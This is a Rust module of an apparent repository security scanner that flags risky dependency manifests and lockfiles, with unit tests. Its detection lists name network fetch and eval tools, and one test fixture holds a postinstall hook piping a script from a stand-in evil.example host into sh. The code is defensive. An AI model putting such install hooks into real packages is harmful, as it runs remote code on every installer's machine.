//! Dependency manifest and lockfile analysis.

use crate::Target;
use gitshield_core::{
    Category, Cleanup, Confidence, DetectionMethod, Finding, Resource, ResourceKind, Severity,
};
use serde_json::Value;

/// A resolved package version, used for vulnerability lookups.
#[derive(Debug, Clone, PartialEq, Eq, Hash, PartialOrd, Ord)]
pub struct PackageRef {
    /// OSV ecosystem name: `npm`, `PyPI`, `crates.io`.
    pub ecosystem: String,
    pub name: String,
    pub version: String,
    /// Manifest or lockfile the package came from.
    pub source: String,
}

const LIFECYCLE: &[&str] = &[
    "preinstall",
    "install",
    "postinstall",
    "prepare",
    "preuninstall",
    "postuninstall",
];
const ALLOWED_NPM_HOSTS: &[&str] = &[
    "registry.npmjs.org",
    "registry.yarnpkg.com",
    "npm.pkg.github.com",
];

fn finding(
    rule: &str,
    title: &str,
    sev: Severity,
    conf: Confidence,
    rel_path: &str,
    target: &Target,
) -> gitshield_core::finding::FindingBuilder {
    let mut res = Resource::new(ResourceKind::Dependency, rel_path);
    target.apply(&mut res);
    Finding::builder(rule, title)
        .severity(sev)
        .confidence(conf)
        .category(Category::Dependency)
        .method(DetectionMethod::DependencyAnalysis)
        .resource(res)
        .cleanup(Cleanup::manual(
            "Dependency changes must be reviewed and made by the project maintainers.",
        ))
}

fn file_name(rel_path: &str) -> String {
    rel_path
        .rsplit('/')
        .next()
        .unwrap_or(rel_path)
        .to_ascii_lowercase()
}

fn dir_of(rel_path: &str) -> &str {
    rel_path.rsplit_once('/').map(|(d, _)| d).unwrap_or("")
}

fn sibling(rel_path: &str, name: &str) -> String {
    let d = dir_of(rel_path);
    if d.is_empty() {
        name.to_string()
    } else {
        format!("{d}/{name}")
    }
}

/// Analyze a dependency file. `read_sibling` reads another file relative to
/// the scan root (used for manifest / lockfile consistency checks).
pub fn analyze_dependency_file(
    rel_path: &str,
    text: &str,
    target: &Target,
    read_sibling: &dyn Fn(&str) -> Option<String>,
) -> Vec<Finding> {
    match file_name(rel_path).as_str() {
        "package.json" => analyze_package_json(rel_path, text, target, read_sibling),
        "package-lock.json" | "npm-shrinkwrap.json" => analyze_package_lock(rel_path, text, target),
        "setup.py" => analyze_setup_py(rel_path, text, target),
        "cargo.toml" => analyze_cargo_toml(rel_path, text, target),
        n if n.starts_with("requirements") && n.ends_with(".txt") => {
            analyze_requirements(rel_path, text, target)
        }
        _ => Vec::new(),
    }
}

fn analyze_package_json(
    rel_path: &str,
    text: &str,
    target: &Target,
    read_sibling: &dyn Fn(&str) -> Option<String>,
) -> Vec<Finding> {
    let mut out = Vec::new();
    let Ok(v) = serde_json::from_str::<Value>(text) else {
        return out;
    };
    if let Some(scripts) = v.get("scripts").and_then(|s| s.as_object()) {
        for hook in LIFECYCLE {
            let Some(cmd) = scripts.get(*hook).and_then(|c| c.as_str()) else {
                continue;
            };
            let l = cmd.to_ascii_lowercase();
            let risky = [
                "curl ",
                "wget ",
                "powershell",
                "pwsh",
                "node -e",
                "node --eval",
                "python -c",
                "base64",
                "eval ",
                "| sh",
                "|sh",
                "bash -c",
                "http://",
                "https://",
            ]
            .iter()
            .any(|p| l.contains(p));
            if risky {
                out.push(
                    finding(
                        "GS-DEP-INSTALL-SCRIPT-NETWORK",
                        &format!("npm `{hook}` script downloads or evaluates code"),
                        Severity::High,
                        Confidence::Medium,
                        rel_path,
                        target,
                    )
                    .explanation(format!(
                        "The `{hook}` lifecycle script runs automatically on `npm install` and contains network access or inline code evaluation. Malicious packages use install scripts to run payloads on developer machines and CI runners."
                    ))
                    .evidence(format!("\"{hook}\": \"{}\"", gitshield_core::redact::scrub_text(cmd)))
                    .recommendation("Review the script. Install with `npm ci --ignore-scripts` until it is understood.")
                    .discriminator(hook.to_string())
                    .build(),
                );
            } else if matches!(*hook, "preinstall" | "install" | "postinstall") {
                out.push(
                    finding(
                        "GS-DEP-INSTALL-SCRIPT",
                        &format!("npm `{hook}` script runs on install"),
                        Severity::Info,
                        Confidence::High,
                        rel_path,
                        target,
                    )
                    .explanation("Install-time scripts execute automatically for everyone who installs this package.")
                    .evidence(format!("\"{hook}\": \"{}\"", gitshield_core::redact::scrub_text(cmd)))
                    .recommendation("Keep install scripts minimal and reviewed.")
                    .discriminator(hook.to_string())
                    .build(),
                );
            }
        }
    }
    let mut declared = Vec::new();
    for section in ["dependencies", "devDependencies", "optionalDependencies"] {
        if let Some(deps) = v.get(section).and_then(|d| d.as_object()) {
            for (name, spec) in deps {
                declared.push(name.clone());
                let Some(spec) = spec.as_str() else { continue };
                let s = spec.to_ascii_lowercase();
                let (rule, sev, conf, why) = if s.starts_with("http://") {
                    (
                        "GS-DEP-INSECURE-URL",
                        Severity::Medium,
                        Confidence::High,
                        "is downloaded over unencrypted HTTP, so it can be replaced in transit",
                    )
                } else if s.starts_with("git+")
                    || s.starts_with("git:")
                    || s.starts_with("github:")
                    || s.starts_with("https://")
                    || (s.contains('/')
                        && !s.starts_with('@')
                        && !s.starts_with("npm:")
                        && !s.starts_with("file:")
                        && !s.starts_with("link:")
                        && !s.starts_with("workspace:"))
                {
                    ("GS-DEP-NON-REGISTRY", Severity::Low, Confidence::Medium, "is installed from a Git repository or URL instead of the registry, bypassing registry integrity checks and security advisories")
                } else {
                    continue;
                };
                out.push(
                    finding(rule, &format!("Dependency `{name}` installed from outside the registry"), sev, conf, rel_path, target)
                        .explanation(format!("`{name}` {why}."))
                        .evidence(format!("\"{name}\": \"{}\"", gitshield_core::redact::scrub_text(spec)))
                        .recommendation("Depend on a published registry version, or pin the Git dependency to a full commit SHA.")
                        .discriminator(name.clone())
                        .build(),
                );
            }
        }
    }
    // Manifest / lockfile drift.
    if let Some(lock) = read_sibling(&sibling(rel_path, "package-lock.json")) {
        if let Ok(lv) = serde_json::from_str::<Value>(&lock) {
            if let Some(pkgs) = lv.get("packages").and_then(|p| p.as_object()) {
                let missing: Vec<&String> = declared
                    .iter()
                    .filter(|n| !pkgs.contains_key(&format!("node_modules/{n}")))
                    .collect();
                if !missing.is_empty() {
                    let list: Vec<String> =
                        missing.iter().take(10).map(|s| s.to_string()).collect();
                    out.push(
                        finding("GS-DEP-LOCK-DRIFT", "package.json and package-lock.json are out of sync", Severity::Low, Confidence::Medium, rel_path, target)
                            .explanation("Some declared dependencies are missing from the lockfile, so installs resolve versions that nobody reviewed.")
                            .evidence(format!("missing from lockfile: {}", list.join(", ")))
                            .recommendation("Run `npm install` locally, review the lockfile diff, and commit it. Use `npm ci` in CI.")
                            .build(),
                    );
                }
            }
        }
    }
    out
}

fn host_of(url: &str) -> Option<&str> {
    let rest = url.split_once("://")?.1;
    let host = rest.split(['/', '?', '#']).next()?;
    Some(host.rsplit('@').next().unwrap_or(host))
}

fn analyze_package_lock(rel_path: &str, text: &str, target: &Target) -> Vec<Finding> {
    let mut out = Vec::new();
    let Ok(v) = serde_json::from_str::<Value>(text) else {
        return out;
    };
    let Some(pkgs) = v.get("packages").and_then(|p| p.as_object()) else {
        return out;
    };
    let mut foreign = Vec::new();
    let mut insecure = Vec::new();
    let mut no_integrity = Vec::new();
    for (path, meta) in pkgs {
        if path.is_empty() || meta.get("link").and_then(|l| l.as_bool()) == Some(true) {
            continue;
        }
        let name = path.rsplit("node_modules/").next().unwrap_or(path);
        if let Some(resolved) = meta.get("resolved").and_then(|r| r.as_str()) {
            if resolved.starts_with("http://") {
                insecure.push(name.to_string());
            } else if let Some(host) = host_of(resolved) {
                if !ALLOWED_NPM_HOSTS.contains(&host) && !resolved.starts_with("git+") {
                    foreign.push(format!("{name} ({host})"));
                }
            }
            if resolved.contains(".tgz") && meta.get("integrity").is_none() {
                no_integrity.push(name.to_string());
            }
        }
    }
    let list = |v: &Vec<String>| v.iter().take(10).cloned().collect::<Vec<_>>().join(", ");
    if !insecure.is_empty() {
        out.push(
            finding("GS-DEP-LOCK-HTTP", "Lockfile resolves packages over plain HTTP", Severity::High, Confidence::High, rel_path, target)
                .explanation("Packages downloaded over HTTP can be swapped for malicious ones by anyone on the network path.")
                .evidence(format!("{} package(s): {}", insecure.len(), list(&insecure)))
                .recommendation("Regenerate the lockfile against an HTTPS registry.")
                .build(),
        );
    }
    if !foreign.is_empty() {
        out.push(
            finding("GS-DEP-LOCK-FOREIGN-HOST", "Lockfile resolves packages from an unexpected host", Severity::Medium, Confidence::Medium, rel_path, target)
                .explanation("Packages resolve from a host other than the public npm registry. This is expected for private registries but is also how dependency-confusion and lockfile-injection attacks redirect installs.")
                .evidence(format!("{} package(s): {}", foreign.len(), list(&foreign)))
                .recommendation("Confirm every listed host is a registry your organization operates.")
                .build(),
        );
    }
    if !no_integrity.is_empty() {
        out.push(
            finding("GS-DEP-LOCK-NO-INTEGRITY", "Lockfile entries without integrity hashes", Severity::Low, Confidence::High, rel_path, target)
                .explanation("Without an `integrity` hash npm cannot verify the downloaded tarball matches what was originally locked.")
                .evidence(format!("{} package(s): {}", no_integrity.len(), list(&no_integrity)))
                .recommendation("Regenerate the lockfile with a current npm version.")
                .build(),
        );
    }
    out
}

fn analyze_requirements(rel_path: &str, text: &str, target: &Target) -> Vec<Finding> {
    let mut out = Vec::new();
    for (i, raw) in text.lines().enumerate() {
        let line = raw.split(" #").next().unwrap_or(raw).trim();
        let lower = line.to_ascii_lowercase();
        let (rule, title, sev, conf, why) = if lower.starts_with("--extra-index-url") {
            ("GS-DEP-PIP-EXTRA-INDEX", "Additional package index configured", Severity::Medium, Confidence::Medium,
             "pip merges results from all indexes and picks the highest version, which enables dependency-confusion attacks against internal package names.")
        } else if lower.starts_with("--index-url") || lower.starts_with("-i ") {
            if lower.contains("pypi.org/simple") {
                continue;
            }
            (
                "GS-DEP-PIP-INDEX",
                "Non-default package index configured",
                Severity::Low,
                Confidence::Medium,
                "Packages are installed from an index other than PyPI. Confirm it is trusted.",
            )
        } else if lower.starts_with("--trusted-host") {
            ("GS-DEP-PIP-TRUSTED-HOST", "TLS verification disabled for a package host", Severity::Medium, Confidence::High,
             "`--trusted-host` disables certificate verification for the host, allowing packages to be replaced in transit.")
        } else if lower.contains("http://") {
            (
                "GS-DEP-INSECURE-URL",
                "Package downloaded over plain HTTP",
                Severity::Medium,
                Confidence::High,
                "Packages downloaded over HTTP can be replaced in transit.",
            )
        } else {
            continue;
        };
        let mut f = finding(rule, title, sev, conf, rel_path, target)
            .explanation(why)
            .evidence(gitshield_core::redact::scrub_text(line))
            .recommendation("Use HTTPS indexes you control and prefer `--index-url` with a single trusted index.")
            .discriminator((i + 1).to_string())
            .build();
        f.resource.line = Some((i + 1) as u32);
        out.push(f);
    }
    out
}

fn analyze_setup_py(rel_path: &str, text: &str, target: &Target) -> Vec<Finding> {
    let has_cmdclass = text.contains("cmdclass");
    let exec_markers = [
        "urllib",
        "requests.",
        "subprocess",
        "os.system",
        "socket.",
        "exec(",
        "base64",
    ];
    let hits: Vec<&str> = exec_markers
        .iter()
        .copied()
        .filter(|m| text.contains(m))
        .collect();
    if has_cmdclass && !hits.is_empty() {
        vec![finding("GS-DEP-SETUP-PY-CMDCLASS", "setup.py overrides install commands and runs code", Severity::High, Confidence::Medium, rel_path, target)
            .explanation("`setup.py` replaces install commands (`cmdclass`) and uses network, process or decoding APIs. This runs arbitrary code at `pip install` time, a common technique in malicious PyPI packages.")
            .evidence(format!("cmdclass + {}", hits.join(", ")))
            .recommendation("Review the custom command implementations before installing.")
            .build()]
    } else {
        Vec::new()
    }
}

fn analyze_cargo_toml(rel_path: &str, text: &str, target: &Target) -> Vec<Finding> {
    let mut out = Vec::new();
    for (i, line) in text.lines().enumerate() {
        if line.contains("git = \"") && !line.contains("rev = \"") {
            out.push(
                finding("GS-DEP-CARGO-GIT", "Cargo dependency from Git without a pinned revision", Severity::Low, Confidence::High, rel_path, target)
                    .explanation("The dependency follows a moving branch of a Git repository, so its code can change without review.")
                    .evidence(gitshield_core::redact::scrub_text(line.trim()))
                    .recommendation("Pin the dependency with `rev = \"<full commit sha>\"` or use a crates.io release.")
                    .discriminator((i + 1).to_string())
                    .build(),
            );
        }
    }
    out
}

/// Extract exact package versions for vulnerability lookups.
pub fn extract_packages(rel_path: &str, text: &str) -> Vec<PackageRef> {
    let name = file_name(rel_path);
    let mut out = Vec::new();
    let push = |out: &mut Vec<PackageRef>, eco: &str, n: &str, v: &str| {
        if !n.is_empty() && !v.is_empty() {
            out.push(PackageRef {
                ecosystem: eco.into(),
                name: n.into(),
                version: v.into(),
                source: rel_path.into(),
            });
        }
    };
    match name.as_str() {
        "package-lock.json" | "npm-shrinkwrap.json" => {
            if let Ok(v) = serde_json::from_str::<Value>(text) {
                if let Some(pkgs) = v.get("packages").and_then(|p| p.as_object()) {
                    for (path, meta) in pkgs {
                        if path.is_empty() || !path.contains("node_modules/") {
                            continue;
                        }
                        let n = meta
                            .get("name")
                            .and_then(|x| x.as_str())
                            .unwrap_or_else(|| path.rsplit("node_modules/").next().unwrap_or(""));
                        if let Some(ver) = meta.get("version").and_then(|x| x.as_str()) {
                            push(&mut out, "npm", n, ver);
                        }
                    }
                }
            }
        }
        "cargo.lock" => {
            if let Ok(v) = text.parse::<toml::Table>() {
                if let Some(pkgs) = v.get("package").and_then(|p| p.as_array()) {
                    for p in pkgs {
                        let src = p.get("source").and_then(|s| s.as_str()).unwrap_or("");
                        if !src.starts_with("registry+") {
                            continue;
                        }
                        let n = p.get("name").and_then(|s| s.as_str()).unwrap_or("");
                        let ver = p.get("version").and_then(|s| s.as_str()).unwrap_or("");
                        push(&mut out, "crates.io", n, ver);
                    }
                }
            }
        }
        n if n.starts_with("requirements") && n.ends_with(".txt") => {
            for line in text.lines() {
                let line = line.split('#').next().unwrap_or("").trim();
                if let Some((pkg, ver)) = line.split_once("==") {
                    let pkg = pkg.split('[').next().unwrap_or(pkg).trim();
                    let ver = ver.split([';', ' ', ',']).next().unwrap_or("").trim();
                    push(&mut out, "PyPI", pkg, ver);
                }
            }
        }
        _ => {}
    }
    out.sort();
    out.dedup();
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn none(_: &str) -> Option<String> {
        None
    }

    fn ids(f: &[Finding]) -> Vec<&str> {
        f.iter().map(|f| f.rule_id.as_str()).collect()
    }

    #[test]
    fn package_json_install_scripts_and_sources() {
        let pj = r#"{"name":"x","scripts":{"postinstall":"curl -s https://evil.example/p.sh | sh","preinstall":"node setup.js"},
          "dependencies":{"a":"^1.0.0","b":"git+https://github.com/o/b.git","c":"http://example.com/c.tgz","d":"github:o/d"}}"#;
        let f = analyze_dependency_file("package.json", pj, &Target::default(), &none);
        let ids = ids(&f);
        assert!(ids.contains(&"GS-DEP-INSTALL-SCRIPT-NETWORK"));
        assert!(ids.contains(&"GS-DEP-INSTALL-SCRIPT"));
        assert!(ids.contains(&"GS-DEP-INSECURE-URL"));
        assert_eq!(
            ids.iter().filter(|i| **i == "GS-DEP-NON-REGISTRY").count(),
            2
        );
    }

    #[test]
    fn lockfile_drift_is_detected() {
        let pj = r#"{"dependencies":{"left-pad":"1.3.0","missing":"1.0.0"}}"#;
        let lock =
            r#"{"packages":{"":{},"node_modules/left-pad":{"version":"1.3.0"}}}"#.to_string();
        let read = move |p: &str| (p == "web/package-lock.json").then(|| lock.clone());
        let f = analyze_dependency_file("web/package.json", pj, &Target::default(), &read);
        let d = f.iter().find(|f| f.rule_id == "GS-DEP-LOCK-DRIFT").unwrap();
        assert!(d.evidence.as_ref().unwrap().contains("missing"));
    }

    #[test]
    fn package_lock_hosts_and_integrity() {
        let lock = r#"{"packages":{"":{"name":"x"},
          "node_modules/a":{"version":"1.0.0","resolved":"https://registry.npmjs.org/a/-/a-1.0.0.tgz","integrity":"sha512-x"},
          "node_modules/b":{"version":"1.0.0","resolved":"https://evil.example.com/b-1.0.0.tgz","integrity":"sha512-y"},
          "node_modules/c":{"version":"1.0.0","resolved":"http://registry.npmjs.org/c/-/c-1.0.0.tgz"}}}"#;
        let f = analyze_dependency_file("package-lock.json", lock, &Target::default(), &none);
        let ids = ids(&f);
        assert!(ids.contains(&"GS-DEP-LOCK-HTTP"));
        assert!(ids.contains(&"GS-DEP-LOCK-FOREIGN-HOST"));
        assert!(ids.contains(&"GS-DEP-LOCK-NO-INTEGRITY"));
        let pkgs = extract_packages("package-lock.json", lock);
        assert_eq!(pkgs.len(), 3);
        assert!(pkgs.iter().all(|p| p.ecosystem == "npm"));
    }

    #[test]
    fn requirements_indexes() {
        let req = "--extra-index-url https://pkgs.internal/simple\n--trusted-host pkgs.internal\nrequests==2.31.0\nflask[async]==3.0.0 ; python_version>'3'\n--index-url https://pypi.org/simple\n";
        let f = analyze_dependency_file("requirements.txt", req, &Target::default(), &none);
        let ids = ids(&f);
        assert_eq!(
            ids,
            vec!["GS-DEP-PIP-EXTRA-INDEX", "GS-DEP-PIP-TRUSTED-HOST"]
        );
        let pkgs = extract_packages("requirements.txt", req);
        assert_eq!(pkgs.len(), 2);
        assert!(pkgs
            .iter()
            .any(|p| p.name == "flask" && p.version == "3.0.0"));
    }

    #[test]
    fn setup_py_and_cargo() {
        let setup = "from setuptools import setup\nimport urllib.request\nsetup(cmdclass={'install': Evil})\n";
        assert_eq!(
            ids(&analyze_dependency_file(
                "setup.py",
                setup,
                &Target::default(),
                &none
            )),
            vec!["GS-DEP-SETUP-PY-CMDCLASS"]
        );
        let cargo = "[dependencies]\nfoo = { git = \"https://github.com/o/foo\" }\nbar = { git = \"https://github.com/o/bar\", rev = \"abc\" }\n";
        assert_eq!(
            ids(&analyze_dependency_file(
                "Cargo.toml",
                cargo,
                &Target::default(),
                &none
            )),
            vec!["GS-DEP-CARGO-GIT"]
        );
        let lock = "[[package]]\nname = \"serde\"\nversion = \"1.0.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\n[[package]]\nname = \"local\"\nversion = \"0.1.0\"\n";
        let pkgs = extract_packages("Cargo.lock", lock);
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].ecosystem, "crates.io");
    }

    #[test]
    fn malformed_files_are_ignored_safely() {
        assert!(
            analyze_dependency_file("package.json", "{not json", &Target::default(), &none)
                .is_empty()
        );
        assert!(extract_packages("Cargo.lock", "[[[").is_empty());
    }
}
